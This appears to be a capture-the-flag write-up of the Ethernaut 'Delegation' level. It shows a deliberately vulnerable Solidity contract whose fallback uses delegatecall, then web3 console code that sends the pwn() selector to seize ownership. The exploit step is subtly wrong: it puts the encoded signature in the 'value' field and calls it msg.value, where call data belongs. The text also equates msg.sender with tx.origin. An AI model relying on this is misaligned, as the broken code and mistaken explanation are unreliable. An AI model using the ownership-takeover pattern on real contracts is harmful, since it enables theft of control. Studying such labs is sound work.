# [Challenge 6: Delegation](https://ethernaut.openzeppelin.com/level/0x73379d8B82Fda494ee59555f333DF7D44483fD58)

The goal of this challenge is to become the owner of the instance.
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Delegate {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function pwn() public {
        owner = msg.sender;
    }
}

contract Delegation {
    address public owner;
    Delegate delegate;

    constructor(address _delegateAddress) {
        delegate = Delegate(_delegateAddress);
        owner = msg.sender;
    }

    fallback() external {
        (bool result,) = address(delegate).delegatecall(msg.data);
        if (result) {
            this;
        }
    }
}
```

## 1. Understanding.
Here we have 2 contracts at one instance. Moreover, `Delegation` has no functions of its own - only constructor and `fallback()` method, that delegates all calls to `Delegate`. The latter one has only one function `pwn()` which just changes the owner to `msg.sender`.

I tried to call it directly via `await contract.pwn()`, but I got an error, signalizing that I can only interact with `Delegation`. And that leads to a conclusion to use `delegatecall` mechanics.

Before this challenge I had no idea this mechanism existed, so here are its features:
1. It allows one contract to call functions in another one using the initial call. To do that, one should encode function's name and arguments (e.g. signature) and pass it as `msg.value`;
2. A very important feature is the preservation of the original `msg.sender`. For example, if I call the first contract that uses `delegatecall`, my address will remain `msg.sender` for the function called via that `delegatecall` in the second contract. E.g. `msg.sender == tx.origin`.
3. Also very important feature is the modification of the initially called contract's storage. Taking the example above, if the second contract's function called by the first contract via `delagatecall` modifies the storage, it'll be the first contract's storage to be modified. 

    *Note: storage modification allpies to variables according to their slot numbers, not names.*

## Hypothesize.
So, to get to `pwn()` I need to call `Delegation` and pass the `pwn()`'s signature as a value, so `delegatecall` would address that function. Also, since `msg.sender == tx.origin`, the owner will be my address.

**The steps are:**
1. Encode `pwn()`'s signature.
2. Send transaction to `Delegation` with encoded signature as `value`.

## Attack.
No need for other contract here, so let's use the Ethernaut's developer tools.

**Step 1: Signature**
```js
const data = web3.eth.abi.encodeFunctionSignature("pwn()");
```

**Step 2: Call Delegation**
```js
await web3.eth.sendTransaction({
    from: player,
    to: contract.address,
    value: data
});
```

**Final check:**
```js
await contract.owner();
```

I see my address, so

### **Challenge solved.**

## Prevent.
This contract is rigged on purpose, so it's hard to recommend something specific. But it is not recommended to use `delegatecall` at all - it's risky, has very small number of purposes and it's just overall complicated. 

At least, do not use it for important mechanics, critical state changes, storage modifications etc.

## What I learned.
The most important lesson here was, as I mentioned, `delegatecall`. I learned:
1. its purpose,
2. how it works,
3. how to interact with it,
4. `msg.sender` preservation,
5. storage modifications,
6. being cautious with the usage of it.